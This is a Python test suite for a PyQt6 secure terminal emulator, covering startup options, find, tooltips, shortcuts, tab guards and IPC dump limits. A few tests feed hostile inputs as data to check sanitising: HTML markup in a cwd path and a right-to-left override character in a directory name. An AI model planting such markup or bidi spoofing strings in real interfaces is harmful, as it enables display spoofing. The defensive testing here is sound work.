#!/usr/bin/python3 -Bsu
## Copyright (C) 2026 - 2026 ENCRYPTED SUPPORT LLC <adrelanos@whonix.org>
## See the file COPYING for copying conditions.

## AI-Assisted

## main() -- boundary + WM options, find bar, status-bar notices, _set_shortcuts cases, tab-op guards, ctl dump-tab, InfoTip, the marker/tooltip fixes, IPC read-path frames, assorted window/icon helpers, _apply_global locks, save-unwritable warn, _open_path, the font-noise handler, main() SIGCHLD-fail, fonts, paste/copy warn modes, the review risk lamp and review bar.
##
## One of the MainWindow / ctl suites split out of the former single 5300-line
## test_mainwin.py. Shared setup, the global dialog/modal stubs, the font-DB
## stubs, the helpers and the pass/fail counters all live in
## test_mainwin_common; see it for the split rationale (fresh window + fresh
## monkeypatch baselines per suite eliminate cross-suite ordering deps). This
## suite builds its OWN MainWindow and reports via finish().

from test_mainwin_common import *          # noqa: F401,F403

win = MainWindow()
win.new_tab()

# Imported/aliased once in sections that now live in earlier suites.
import io as _io                                 # noqa: E402
import contextlib as _ctx                        # noqa: E402
from pathlib import Path                          # noqa: E402
from PyQt6.QtWidgets import QFileDialog, QPushButton  # noqa: E402
from PyQt6.QtCore import Qt, QPoint              # noqa: E402
from PyQt6.QtCore import Qt as _QtIL             # noqa: E402
from PyQt6.QtGui import QDesktopServices as _QDS  # noqa: E402

# --- main(): the -- boundary and the WM name/class startup options ------------
_o_argv2 = sys.argv[:]
_o_sr3 = M.ipc.send_request
_o_qa2 = M.QApplication
_o_qexec2 = QApplication.exec
_o_chld2 = __import__('signal').getsignal(__import__('signal').SIGCHLD)
try:
    # --test-canary AFTER a `--` belongs to the child and is NOT fired
    M.ipc.send_request = lambda *_a, **_k: None


    class _AP2:
        def __call__(self, _a):
            return APP

        def __getattr__(self, _n):
            return getattr(QApplication, _n)

    M.QApplication = _AP2()
    M.QFontDatabase = _FontDBPresent    # startup is font-independent here
    QApplication.exec = lambda _s: 0
    sys.argv = ['secure-terminal', '--new-instance', '--name', 'wmname',
                '--class', 'wmclass']
    eq(M.main(), 0, 'main: --name/--class set the WM name/class during startup')
    # a `--` before --test-canary means the canary belongs to the child command
    sys.argv = ['secure-terminal', '--new-instance', '--', '--test-canary']
    ok(M.main() == 0, 'main: --test-canary after -- is left to the child')
    # the missing-default-font wiring: main() -> `if not _require_default_font():
    # return 1`. Asserted here (after the threaded handoff test) on purpose -- see
    # the note in the font block above.
    M.QFontDatabase = _FontDBAbsent
    sys.argv = ['secure-terminal', '--new-instance', '--title', 'nofont']
    with _ctx.redirect_stderr(_io.StringIO()):
        eq(M.main(), 1, 'font: main() exits 1 when the default font is missing')
    M.QFontDatabase = _FontDBPresent
    # the missing-confusables-data wiring: main() -> `if not _require_confusables_data():
    # return 1` (before QApplication). Force the sanitize gate to fail.
    import secure_terminal.sanitize as _san4
    _saved_rcd4 = _san4.require_confusables_data

    def _rcd_boom4():
        raise RuntimeError('forced: no confusables data')

    _san4.require_confusables_data = _rcd_boom4
    sys.argv = ['secure-terminal', '--new-instance', '--title', 'noconf']
    try:
        with _ctx.redirect_stderr(_io.StringIO()):
            eq(M.main(), 1,
               'confusables: main() exits 1 when the confusables data is unavailable')
    finally:
        _san4.require_confusables_data = _saved_rcd4
finally:
    sys.argv = _o_argv2
    M.ipc.send_request = _o_sr3
    M.QApplication = _o_qa2
    M.QFontDatabase = _REAL_QFONTDB
    QApplication.exec = _o_qexec2
    __import__('signal').signal(__import__('signal').SIGCHLD, _o_chld2)

# --- find bar: all-tabs and single-tab search + stepping ----------------------
while win.tabs.count() < 2:
    win.new_tab()
win.show_find()
win._find_bar.all_tabs.setChecked(True)
win._find_bar.input.setText('e')
win._find_update()                          # all-tabs, with a query
win._find_bar.input.setText('')
win._find_update()                          # all-tabs, no query
win._find_bar.input.setText('zzz-no-such-match')
win._find_update()                          # all-tabs, no matches
win._find_bar.all_tabs.setChecked(False)
win._find_bar.input.setText('e')
win._find_update()                          # single-tab, with a query
win._find_step(False)
win._find_step(True)                        # backward, wrap
win._find_bar.input.setText('')
win._find_step(False)                       # no query -> return
ok(True, 'find bar: all-tabs and single-tab search + stepping run')

# --- status-bar notifications, bell label, tray bell, cwd tooltip -------------
win._on_notify('a notification')
win._default_bell_sound = '/usr/share/sounds/example.wav'
ok('Sound file:' in win._bell_sound_label(), '_bell_sound_label names the file')
win._default_bell_sound = ''
_bt = win.current()
win._on_bell_tray(_bt, 'label')
win._on_cwd_changed(_bt, '/tmp/some/where')  # nosec B108 -- literal path string arg to a handler under test; nothing is created
ok(True, 'notification, bell-tray and cwd-changed handlers run')
# SEC-2: the OSC-7 cwd tooltip must be html-escaped (setTabToolTip renders rich text), or
# a cwd path could inject markup -- the sibling _refresh_tab_label already escapes.
win._on_cwd_changed(_bt, '/<img src=x>')  # nosec B108 -- literal handler arg, nothing created
_cwdtip = win.tabs.tabToolTip(win.tabs.indexOf(_bt))
ok('<img' not in _cwdtip and '&lt;img' in _cwdtip,
   'SEC-2: an OSC-7 cwd path is html-escaped in the tab tooltip (no raw markup)')
# SEC-2b: the cwd FALLBACK (the /proc paths shell_cwd/cwd_basename, used when NO OSC-7 cwd was
# received) must be sanitize_title'd -- html.escape alone does NOT strip a bidi/RLO byte, so a
# real directory name carrying one would ride into the rich-text tooltip. The sibling tab LABEL
# already sanitizes (_refresh_tab_label); the tooltip cwd row did not.
win._osc_cwd.pop(_bt, None)                  # force the fallback (no stored OSC-7 cwd)
_RLO = chr(0x202E)
_bt.shell_cwd = lambda: '/home/user/' + _RLO + 'evil'    # a real fs path carrying an RLO
_bt.cwd_basename = lambda: _RLO + 'evil'
_fbtip = win._tab_tooltip(_bt)
ok(_RLO not in _fbtip,
   'SEC-2b: a bidi/RLO byte in the /proc cwd fallback is stripped from the tab tooltip')

# instance-group row: hovering a tab identifies which instance group the window belongs to.
ok('instance group: default' in win._tab_tooltip(_bt),
   'the tab tooltip shows the instance-group (default)')
win._instance_group = 'projectX'
ok('instance group: projectX' in win._tab_tooltip(_bt),
   'the tab tooltip reflects a non-default instance-group')
win._instance_group = 'default'                          # restore for later assertions

# --- _set_shortcuts: a reserved key, a duplicate, and an unknown ident ---------
_ids = list(win._shortcuts)[:2]
_probs = win._set_shortcuts({_ids[0]: 'Ctrl+C',           # reserved terminal key
                             _ids[1]: 'Ctrl+G',
                             'no-such-ident': 'Ctrl+H'})   # unknown -> skipped
ok(isinstance(_probs, list)
   and any('reserved for the terminal' in _p for _p in _probs),
   '_set_shortcuts: a reserved key (Ctrl+C) is reported by name (real detection, not the lock guard)')
_dup = win._set_shortcuts({_ids[0]: 'Ctrl+J', _ids[1]: 'Ctrl+J'})   # duplicate
ok(isinstance(_dup, list)
   and any('assigned to more than one action' in _p for _p in _dup),
   '_set_shortcuts: a duplicate binding is reported (real duplicate detection)')

# --- tab-op guards on invalid targets -----------------------------------------
from PyQt6.QtGui import QColor as _QC        # noqa: E402
win.rename_tab(-1)                           # index < 0 -> return (no dialog)
win.set_tab_color(-1, _QC('#ff0000'))        # index < 0 -> return
win.zoom_reset()                             # -> set_zoom(100)
_other = MainWindow()
_other.new_tab()
win._refresh_tab_label(_other.tabs.widget(0))  # a term not in this window -> return
_other.deleteLater()
APP.processEvents()
ok(True, 'tab-op guards on invalid targets are no-ops')

# _pick_custom_tab_color stale-index across the modal (same class as rename/save, but a
# wrong-TARGET not a crash): the colour picker is modal, and a background tab's shell can
# exit during it, shifting indices. The captured index must be re-resolved from the TARGET
# term after the modal, or set_tab_color colours the tab now at the stale index. Uses a
# THROWAWAY window (torn down here) so the tab churn never reaches the suite teardown.
from PyQt6.QtWidgets import QColorDialog        # noqa: E402
_pcw = MainWindow()
_pcw._persist_session = False
while _pcw.tabs.count() < 4:
    _pcw.new_tab()
_pc_bg = _pcw.tabs.widget(0)                     # a lower-index background tab
_pc_target = _pcw.tabs.widget(2)                 # the tab the picker is opened for
_pc_extra = _pcw.tabs.widget(3)                  # ends up at the stale index 2 after the close
_pc_bg.has_foreground_program = lambda: False    # close_tab needs no confirm
_pc_bg.shutdown = lambda: None                    # stub only the tab closed mid-modal
def _pick_closes_bg(*_a, **_k):
    _pcw.close_tab(_pcw.tabs.indexOf(_pc_bg))     # index 0 exits -> 2 shifts to 1, 3 to 2
    APP.processEvents()
    return _QC('#123456')
_ogc = QColorDialog.getColor
try:
    QColorDialog.getColor = staticmethod(_pick_closes_bg)
    _pcw._pick_custom_tab_color(2)               # stale index 2 now points at _pc_extra
finally:
    QColorDialog.getColor = _ogc
ok(_pcw._tab_colors.get(_pc_target) == '#123456',
   '_pick_custom_tab_color: the colour lands on the target tab, not the stale index')
ok(_pcw._tab_colors.get(_pc_extra) != '#123456',
   '_pick_custom_tab_color: the tab now at the stale index is not mis-coloured')
while _pcw.tabs.count() > 0:                      # reap the survivors' ptys, then drop it
    _pcw.close_tab(0)
_pcw.deleteLater()
APP.processEvents()

# _on_clipboard_read_requested stale-term across the modal (HIGH -- whole-app crash): a
# program asks to read the clipboard (OSC 52) then its shell exits during the request
# dialog; _on_shell_exited->close_tab frees term, then grant_clipboard_read on the dead
# QObject aborts the WHOLE app. The _tab_is_live guard must skip the grant if the tab
# closed. Throwaway window; mock QDialog.exec to kill the tab from inside the modal.
from PyQt6.QtWidgets import QDialog                # noqa: E402
_crw = MainWindow()
_crw._persist_session = False
_cr_term = _crw.current()
_cr_term.has_foreground_program = lambda: False   # close_tab needs no confirm
_cr_term.shutdown = lambda: None                   # stub only the tab closed mid-modal
_cr_calls = []
_cr_term.grant_clipboard_read = lambda d: _cr_calls.append(d)   # spy: must NOT be called
_oexec = QDialog.exec
def _exec_kills_tab(_self):
    _crw.close_tab(_crw.tabs.indexOf(_cr_term))    # the tab's shell exits mid-dialog
    APP.processEvents()                            # let deleteLater free it
    return 0
try:
    QDialog.exec = _exec_kills_tab
    _crw._on_clipboard_read_requested(_cr_term)    # must NOT crash, must NOT grant
finally:
    QDialog.exec = _oexec
ok(_cr_calls == [],
   '_on_clipboard_read_requested: a tab closed during the dialog is not granted (no crash)')
while _crw.tabs.count() > 0:
    _crw.close_tab(0)
_crw.deleteLater()
APP.processEvents()

# --- ctl: dump-tab tail-cap, an unknown ctl op --------------------------------
if win.tabs.count() == 0:
    win.new_tab()
_t0b = win.tabs.widget(0)
_tid0b = win._tab_ids.get(_t0b)
# Isolate from prior-test pollution on this SHARED tab: a WIDE winsize so the test
# string cannot soft-wrap mid-word, and a LEADING NEWLINE to end any partial input a
# prior test left on the current line. Without both, the last line was only the
# wrapped tail (e.g. 'of text' when a prior 'echo' + a narrow width wrapped
# 'echohello world of text' mid-word) -- the offscreen ordering flake that passed in
# isolation but failed under the full-suite ordering.
_t0b._set_winsize(200, 50)
_t0b._append('\nhello world of text')
# COR-7: --lines 0 must dump ZERO lines, not the whole tab. The server's `lines > 0` guard
# defaulted 0 to a full dump, and text.split('\n')[-0:] is the WHOLE list (negative-zero).
_rl0 = win._ipc_ctl('ctl-dump-tab', {'tab': 'id:%d' % _tid0b, 'lines': 0})
ok(_rl0['ok'] and _rl0['text'] == '',
   'COR-7: ctl-dump-tab lines=0 dumps zero lines, not the full tab')
_rl1 = win._ipc_ctl('ctl-dump-tab', {'tab': 'id:%d' % _tid0b, 'lines': 1})
ok(_rl1['ok'] and 'hello world of text' in _rl1['text'],
   'COR-7: ctl-dump-tab lines=1 still dumps the last line')
# --lines N with N > available must return ALL lines. Base used [-lines:] (correct for N>len);
# the len=0 fix regressed it to parts[len-lines:] -- a negative start returning only the last
# (lines-len) lines. Multi-line tab, request one more than it has -> all lines, not just one.
_t0b._append('\nCANARY-DUMP-L2\nCANARY-DUMP-L3')
_parts_now = _t0b.toPlainText().split('\n')
_rlN = win._ipc_ctl('ctl-dump-tab', {'tab': 'id:%d' % _tid0b, 'lines': len(_parts_now) + 1})
ok(_rlN['ok'] and _rlN['text'].split('\n') == _parts_now,
   'COR-7: ctl-dump-tab --lines > available returns ALL lines, not just the last')
# bool is an int subclass: lines=true must be REJECTED (full dump), not sliced as lines=1.
_rlb = win._ipc_ctl('ctl-dump-tab', {'tab': 'id:%d' % _tid0b, 'lines': True})
ok(_rlb['ok'] and _rlb['text'].split('\n') == _parts_now,
   'COR-7: ctl-dump-tab lines=true (bool) is rejected -> full dump, not lines=1')
_o_dumpmax = M._DUMP_MAX
try:
    M._DUMP_MAX = 4                          # force the tail-cap branch
    _rr = win._ipc_ctl('ctl-dump-tab', {'tab': 'id:%d' % _tid0b})
    ok(_rr['ok'] and len(_rr['text']) <= 4, 'ctl dump-tab tail-caps to _DUMP_MAX')
finally:
    M._DUMP_MAX = _o_dumpmax
# F4: dump-tab bounds the ENCODED frame, not the character count -- non-ASCII expands
# ~6x under json.dumps(ensure_ascii), so a char cap alone could overflow the IPC frame
# and the client would drop it. Force a tiny frame cap + non-ASCII content past it.
import secure_terminal.ipc as _ipc4              # noqa: E402
import json as _json4                            # noqa: E402
_o_maxreq = _ipc4._MAX_REQUEST
try:
    _ipc4._MAX_REQUEST = 200
    _t0b._append('\u2603' * 200)             # snowmen: ~6 encoded bytes each
    _r4 = win._ipc_ctl('ctl-dump-tab', {'tab': 'id:%d' % _tid0b})
    ok(_r4['ok'], 'F4: dump-tab succeeds even when the raw text overflows the frame')
    ok(len(_json4.dumps(_r4).encode('utf-8')) <= _ipc4._MAX_REQUEST,
       'F4: the dump-tab reply is bounded by the ENCODED frame, not the char count')
finally:
    _ipc4._MAX_REQUEST = _o_maxreq
ok(not win._ipc_ctl('ctl-bogus', {})['ok'], 'ctl: an unknown ctl op is rejected')

# --- InfoTip: hide when the pointer is away, and a hard-destroyed source -------
from PyQt6 import sip                                           # noqa: E402
_tip2 = M.InfoTip(win)
_probe2 = MainWindow()
_tip2.show_for(_probe2, 'x', 100, 'light')
sip.delete(_probe2)                          # force-destroy the C++ source object
_tip2._check_pointer()                        # mapToGlobal raises RuntimeError -> caught
_tip2.hide()
_tip2._source = None
_tip2._check_pointer()                        # not over tip or source -> hide + stop
ok(_tip2._source is None, 'InfoTip: a destroyed source is handled and it hides')
# regression: a long tip at a high zoom must NOT be clipped (the wrapped last line
# used to vanish), and the tip must not be maximizable full-screen (max size capped
# to content, so a WM maximize is a no-op and the pointer poll can still hide it)
_longtip = ('The monospace font family used for the terminal grid. The default Hack '
            'avoids confusable glyphs and has no ligatures. Applies to every tab.')
_tip2.show_for(win, _longtip, 300, 'light')
ok(_tip2.height() >= _tip2.heightForWidth(_tip2.width()),
   'InfoTip: a long tip at high zoom fits its wrapped text (not clipped)')
ok(_tip2.maximumSize() == _tip2.size(),
   'InfoTip: max size is capped to content, so a WM maximize is a no-op')
_tip_running = _tip2._poll.isActive()
_tip2.close()
ok(_tip_running and not _tip2._poll.isActive(),
   'InfoTip: closeEvent stops the pointer poll')
_tip2.deleteLater()
APP.processEvents()

# --- InfoTip readability: the card background paints opaque and contrasts the text -----
# The reported black-on-black was the InfoTip card background not painting under
# WA_TranslucentBackground; InfoTip.paintEvent now fills the card explicitly. Grab the
# rendered pixels and assert the light-theme card renders light (opaque) and clears the
# shared contrast guard vs the text colour. (Style-independent: grab() bypasses the
# platform compositor, so this guards gross regressions; the real fix is the explicit fill.)
from secure_terminal import sanitize as _san_tt                # noqa: E402
_rt = M.InfoTip(win)
_rt.show_for(win, 'readable?', 100, 'light')
APP.processEvents()
_rt_img = _rt.grab().toImage()
_rt_bgpix = _rt_img.pixelColor(6, 6)                            # just inside the border+padding
_rt_bg = (_rt_bgpix.red(), _rt_bgpix.green(), _rt_bgpix.blue())
_rt_fg_hex = M._TIP_COLORS['light'][1]
_rt_fg = (int(_rt_fg_hex[1:3], 16), int(_rt_fg_hex[3:5], 16), int(_rt_fg_hex[5:7], 16))
ok(_san_tt.luminance(_rt_bg) > 127,
   'InfoTip: the light-theme card background renders light (opaque), not dark-on-dark')
ok(not _san_tt.too_close(_rt_bg, _rt_fg),
   'InfoTip: the card background and text colour clear the contrast threshold (readable)')
_rt.close()
_rt.deleteLater()
APP.processEvents()
# Every _TIP_COLORS pair must itself be readable (bg vs fg clears the contrast guard).
for _thm, (_cbg, _cfg, _cbd) in M._TIP_COLORS.items():
    _cbg_rgb = (int(_cbg[1:3], 16), int(_cbg[3:5], 16), int(_cbg[5:7], 16))
    _cfg_rgb = (int(_cfg[1:3], 16), int(_cfg[3:5], 16), int(_cfg[5:7], 16))
    ok(not _san_tt.too_close(_cbg_rgb, _cfg_rgb),
       'InfoTip: the %s tooltip card has readable bg/fg contrast' % _thm)

# A tab's per-tab tooltip renders through the InfoTip filter, not Qt's native (dark-on-dark)
# tab tooltip: a ToolTip help-event over a tab shows that tab's own tooltip via InfoTip.
# Drive win's OWN filter directly -- several MainWindows in this suite each install a
# _ToolTipFilter on the app, and app filters fire most-recent-first, so a bare sendEvent
# could be served by another window's tip; a direct call pins the assertion to win's tip.
from PyQt6.QtGui import QHelpEvent as _QHE_tt              # noqa: E402
from PyQt6.QtCore import QEvent as _QEv_tt                 # noqa: E402
win.resize(800, 400)
win.show()
APP.processEvents()
_ttbar = win.tabs.tabBar()
win.tabs.setTabToolTip(0, 'TABHINT-xyz')
_ttpos = _ttbar.tabRect(0).center()
_tthandled = win._tip_filter.eventFilter(
    _ttbar, _QHE_tt(_QEv_tt.Type.ToolTip, _ttpos, _ttbar.mapToGlobal(_ttpos)))
_ttip = win._tip_filter._tip
ok(_tthandled and _ttip.isVisible() and 'TABHINT-xyz' in _ttip.text(),
   'the tab bar per-tab tooltip renders through the InfoTip filter (not the native tab tooltip)')
_ttip.hide()
_ttip._poll.stop()
# Only the window's own tab bar has escaped tab tooltips. Those of any other tab bar are
# plain text, and must not be read as HTML by the app-wide filter.
from PyQt6.QtCore import Qt as _Qt_tt                    # noqa: E402
from PyQt6.QtWidgets import QTabBar as _QTabBar_tt        # noqa: E402
ok(_ttip.textFormat() == _Qt_tt.TextFormat.RichText,
   'the tooltip of the window tab bar is rich text')
_plainbar = _QTabBar_tt()
_plainbar.addTab('x')
_plainbar.setTabToolTip(0, '<b>literal</b>')
_plainbar.show()
APP.processEvents()
_plainpos = _plainbar.tabRect(0).center()
win._tip_filter.eventFilter(
    _plainbar, _QHE_tt(_QEv_tt.Type.ToolTip, _plainpos, _plainbar.mapToGlobal(_plainpos)))
ok(_ttip.textFormat() == _Qt_tt.TextFormat.PlainText and _ttip.text() == '<b>literal</b>',
   'the tooltip of another tab bar is literal text')
_plainbar.close()


# setTextFormat applies the new format to the text still set, so the previous tip must be gone.
_seen_tt = []


def _record_format(fmt):
    _seen_tt.append(_ttip.text())
    type(_ttip).setTextFormat(_ttip, fmt)


_ttip.setTextFormat = _record_format
_ttip.show_for(win, '<i>new</i>', 100, win.current_theme_key(), rich=True)
del _ttip.setTextFormat
ok(_seen_tt == [''], 'the previous tooltip is cleared before the text format changes')
_ttip.hide()
_ttip._poll.stop()
# Regression: the tip must anchor to the HOVERED tab's rect, not the whole tab bar --
# else _place uses the bar's left edge (far left of the window), the tip lands away from
# the pointer, and the leave-poll dismisses it before it can be reached. Hover a RIGHT
# tab and assert at_rect == that tab's global rect (old code passed at_rect=None).
from PyQt6.QtCore import QRect as _QRect_tt               # noqa: E402
while win.tabs.count() < 4:
    win.new_tab()
_ridx = win.tabs.count() - 1
# Settle BEFORE setting the custom tooltip, then set it with NO event-loop pump before the
# eventFilter reads it. Two races collapse here, both only under heavy parallel-coverage load:
#  1) QTabBar lays its tabs out on a QUEUED relayout, so tabAt(tabRect(_ridx).center()) must
#     agree with _ridx before _rpos will hit _ridx in the eventFilter (else it anchors + labels
#     the wrong tab -- the exact-rect assert's failure mode).
#  2) a tab's OWN 'tab id / command' tooltip is set ASYNCHRONOUSLY when its child pty starts;
#     if that update fires AFTER we set the custom hint it CLOBBERS it, so the eventFilter reads
#     'tab id: N...' and the render assert's 'RIGHTTAB-hint' text check fails.
# Pumping until the geometry is self-consistent also lets that async tab-tooltip update land;
# THEN set the custom tooltip and read it with no further pump. The eventFilter reads
# tabToolTip(idx) BEFORE it show_for()s, so with no pump between the set and the read nothing
# can clobber it. A genuine layout failure still surfaces (wait_for returns after its timeout).
wait_for(lambda: _ttbar.tabAt(_ttbar.tabRect(_ridx).center()) == _ridx)
win.tabs.setTabToolTip(_ridx, 'RIGHTTAB-hint')
_rrect = _ttbar.tabRect(_ridx)
_rpos = _rrect.center()
_rhandled = win._tip_filter.eventFilter(
    _ttbar, _QHE_tt(_QEv_tt.Type.ToolTip, _rpos, _ttbar.mapToGlobal(_rpos)))
_rtip = win._tip_filter._tip
_expect_rect = _QRect_tt(_ttbar.mapToGlobal(_rrect.topLeft()), _rrect.size())
ok(_rhandled and _rtip.isVisible() and 'RIGHTTAB-hint' in _rtip.text(),
   'the right-side tab tooltip renders through the InfoTip filter')
ok(_rtip._src_rect == _expect_rect,
   'the tab tooltip anchors to the hovered tab rect (not the tab bar left edge)')
_rtip.hide()
_rtip._poll.stop()

# Hover ROUTING (in-window): a codepoint hover shows the char info via the window's InfoTip
# (selectable + zoomable, anchored at the glyph), not Qt's plain tooltip; a hover off it
# hides that tip. Uses a throwaway tab so the main tab's mode/content is untouched.
from PyQt6.QtGui import QHelpEvent as _QHE_hw, QTextCursor as _QTC_hw  # noqa: E402
from PyQt6.QtCore import QEvent as _QEv_hw, QPoint as _QP_hw, Qt as _Qt_hw  # noqa: E402
win.new_tab()
_hwterm = win.current()
_hwterm.apply_mode('reveal')
_hwterm.resize(600, 200)
_hwterm.show()
# euro -> a reveal badge (>= 8 cells). On its own line, so the shell prompt cannot overwrite
# it; as output, so the re-wrap after the resize keeps it.
feed_output(_hwterm, ('\r\n' + chr(0x20AC) + '\r\n').encode())
pump(100)
_hwpos = _hwterm.toPlainText().index('<U+20AC') + 4
_hwca = _QTC_hw(_hwterm.document()); _hwca.setPosition(_hwpos)
_hwcb = _QTC_hw(_hwterm.document()); _hwcb.setPosition(_hwpos + 1)
_hwra = _hwterm.cursorRect(_hwca); _hwrb = _hwterm.cursorRect(_hwcb)
_hwx = (_hwra.x() + _hwrb.x()) // 2 if _hwrb.x() > _hwra.x() else _hwra.x() + 3
_hwpt = _QP_hw(_hwx, _hwra.center().y())
ok(_hwterm._hover_tip_window() is win,
   'an in-window terminal routes hovers to the window InfoTip')
_hwtip = win._tip_filter._tip
ok(_hwterm.event(_QHE_hw(_QEv_hw.Type.ToolTip, _hwpt, _hwterm.viewport().mapToGlobal(_hwpt)))
   and _hwtip.isVisible() and 'U+20AC' in _hwtip.text(),
   'a codepoint hover shows the char-info InfoTip (selectable/zoomable), not a plain tooltip')
ok(bool(_hwtip.textInteractionFlags() & _Qt_hw.TextInteractionFlag.TextSelectableByMouse),
   'the codepoint hover tip is selectable (InfoTip, not the plain QToolTip)')
# _glyph_rect must be the real cell BOX, not the 0-width hidden caret -- else the glyph-scoped
# leave-poll self-dismisses over a wide cell / at high zoom.
ok(_hwterm._glyph_rect(_hwpt).width() > 1,
   'the glyph anchor rect is the real cell box, not a 0-width caret')
# show_hover_tip must re-anchor when the glyph (at_rect) changes even if the text is identical
# (moving to another copy of the same character), not early-return and stick at the old glyph.
from PyQt6.QtCore import QRect as _QRect_hw            # noqa: E402
_hw_rA = _QRect_hw(120, 90, 14, 18)
_hw_rB = _QRect_hw(320, 90, 14, 18)
win.show_hover_tip(_hwterm, 'reanchor-same-text', _hw_rA)
win.show_hover_tip(_hwterm, 'reanchor-same-text', _hw_rB)
ok(_hwtip._src_rect == _hw_rB,
   'show_hover_tip re-anchors on an at_rect change even with identical text')
win.show_hover_tip(_hwterm, 'reanchor-same-text', _hw_rB)   # anchor+text+rect all identical
ok(_hwtip._src_rect == _hw_rB and _hwtip.text() == 'reanchor-same-text',
   'show_hover_tip is idempotent when anchor, text AND at_rect all match (no re-show)')
ok(_hwterm._glyph_rect(_QP_hw(_hwterm.viewport().width() - 3,
                              _hwterm.viewport().height() - 3)).width() >= 1,
   '_glyph_rect over empty space returns a minimal rect (fallback), not a crash')
_hwterm.event(_QHE_hw(_QEv_hw.Type.ToolTip, _hwpt, _hwterm.viewport().mapToGlobal(_hwpt)))
ok(_hwtip.isVisible(), 'a repeated hover over the same glyph keeps the tip up (no toggle)')
_hw_empty = _QP_hw(_hwterm.viewport().width() - 2, _hwterm.viewport().height() - 2)
_hwterm.event(_QHE_hw(_QEv_hw.Type.ToolTip, _hw_empty,
                      _hwterm.viewport().mapToGlobal(_hw_empty)))
ok(not _hwtip.isVisible(), 'a hover off the codepoint hides the char-info tip')
win.hide_hover_tip(win)                               # nothing of that anchor shows -> no-op
ok(not _hwtip.isVisible(), 'hide_hover_tip is a no-op when nothing of that anchor shows')
win.close_tab(win.tabs.indexOf(_hwterm))
APP.processEvents()

# --- #95: a settings (i) marker is a CLICK target that pops the copyable InfoTip
from PyQt6.QtCore import Qt as _Qt95, QEvent as _QEvent95       # noqa: E402
# The (i) marker is a LINK, so the label TEXT stays selectable for copy; ACTIVATING the
# link (not clicking anywhere on the label) pops the tip and toggles it on the next.
_il = M._InfoLabel('Theme ' + M._InfoLabel._MARK, 'the theme risk explanation', win)
ok('href="tip"' in _il.text()
   and bool(_il.textInteractionFlags() & _Qt95.TextInteractionFlag.LinksAccessibleByMouse),
   '#95: the info (i) marker is a clickable link (the click target)')
_il.linkActivated.emit('tip')
_iltip = win._tip_filter._tip
ok(_iltip.isVisible() and 'theme risk explanation' in _iltip.text(),
   '#95: activating an (i) marker shows the copyable InfoTip with the row help')
_iltip.hide()
_iltip._poll.stop()

# --- #132: a second activation of the SAME (i) marker toggles the tip closed ----
_il.linkActivated.emit('tip')
ok(_iltip.isVisible(), '#132: first activation re-opens the InfoTip')
_il.linkActivated.emit('tip')
ok(not _iltip.isVisible(),
   '#132: a second activation of the same marker hides it (toggle)')
_iltip._poll.stop()

# --- #130: the View > Paste delay check-mark follows the current delay ---------
win.set_paste_delay(5)                            # a preset -> that entry checks
ok(win._paste_delay_actions[5].isChecked()
   and not win._paste_delay_actions[0].isChecked(),
   '#130: setting a preset paste delay checks that menu entry')
win.set_paste_delay(7)                            # not a preset -> none checked
ok(not any(a.isChecked() for a in win._paste_delay_actions.values()),
   '#130: a custom paste delay leaves every menu entry unchecked')
win.set_paste_delay(3)                            # restore the default preset

# --- #128: menu hints are left to Qt's native tooltip (stacks above the popup);
# a non-menu widget still gets the copyable tool-window InfoTip -----------------
from PyQt6.QtWidgets import QMenu as _QMenu128                  # noqa: E402
from PyQt6.QtGui import QHelpEvent as _QHelpEvent128            # noqa: E402
_menu128 = _QMenu128(win)
_menu128.addAction('X').setToolTip('menu hint')
_he128 = _QHelpEvent128(_QEvent95.Type.ToolTip, QPoint(1, 1), QPoint(1, 1))
win._tip_filter._tip.hide()
win._tip_filter.eventFilter(_menu128, _he128)     # QMenu -> left to Qt
ok(not win._tip_filter._tip.isVisible(),
   '#128: a menu ToolTip is left to Qt, not shown as the tool-window InfoTip')
_wtip128 = M.QLabel('x', win)
_wtip128.setToolTip('row help 128')
ok(win._tip_filter.eventFilter(_wtip128, _he128)
   and win._tip_filter._tip.isVisible(),
   '#128: a non-menu widget still shows the copyable InfoTip')
win._tip_filter._tip.hide()
win._tip_filter._tip._poll.stop()

# the tool-window InfoTip text stays SELECTABLE + copyable after the minimal-crisp
# restyle (the style change must never drop the interaction flags), and carries the
# crisp look (4px radius) + the theme card colours.
_tipsel = M.InfoTip(win)
_tipsel.show_for(win, 'selectable tip text', 100, 'dark')
_selflags = _tipsel.textInteractionFlags()
ok(bool(_selflags & _QtIL.TextInteractionFlag.TextSelectableByMouse)
   and bool(_selflags & _QtIL.TextInteractionFlag.TextSelectableByKeyboard),
   'InfoTip text is selectable by mouse + keyboard (copyable)')
ok('border-radius:4px' in _tipsel.styleSheet(),
   'InfoTip uses the minimal-crisp 4px radius')
_tc_bg, _tc_fg, _ = M._TIP_COLORS['dark']
ok(_tc_bg in _tipsel.styleSheet() and _tc_fg in _tipsel.styleSheet(),
   'InfoTip paints the theme card colours (bg + fg)')
_tipsel.hide()
_tipsel._poll.stop()

# --- a tooltip over an application-MODAL dialog must stay selectable/copyable ---
# QDialog.exec() runs the Global settings / About / ... dialogs application-modal,
# which blocks mouse input to every top-level not in the modal's transient chain. The
# shared InfoTip is a tool window parented (for lifetime) to the MAIN window, so over a
# modal dialog it showed but could not be marked/copied (the reported settings-tooltip
# bug). show_for now points the tip's TRANSIENT parent at the active modal widget so Qt
# stops blocking it. Assert the retarget (the mechanism -- a real modal input-block
# cannot be simulated: QTest posts events directly, bypassing platform modality).
# Canary: without the fix the tip's transient parent stays the main window, not _mdlg.
from PyQt6.QtWidgets import QDialog as _QDlg_modal              # noqa: E402
win.show()
APP.processEvents()
_mdlg = _QDlg_modal(win)
_mdlg.setModal(True)
_mdlg.show()
APP.processEvents()
ok(QApplication.activeModalWidget() is _mdlg,
   'modal-tip: the test dialog is the active modal widget')
_mtip = win._tip_filter._tip
_mtip.show_for(_mdlg, 'copyable over a modal dialog', 100, 'light')
APP.processEvents()
ok(_mtip.windowHandle() is not None
   and _mtip.windowHandle().transientParent() is _mdlg.windowHandle(),
   'modal-tip: InfoTip retargets its transient parent to the modal dialog (input unblocked)')
_mtip.hide()
_mtip._poll.stop()
_mdlg.close()
_mdlg.deleteLater()
APP.processEvents()

# --- _set_shortcuts skips an unknown ident in the apply loop ------------------
ok(isinstance(win._set_shortcuts({'unknown-x': ''}), list),
   '_set_shortcuts: an unknown ident is skipped')

# --- _find_tab / ctl-ls skip a stale term no longer in the tab bar ------------
from secure_terminal.terminal import SecureTerminal             # noqa: E402
_stale = SecureTerminal(command='/bin/cat')
win._tab_ids[_stale] = 987654
ok(win._find_tab('id:987654') is None, '_find_tab: a stale tab id is skipped')
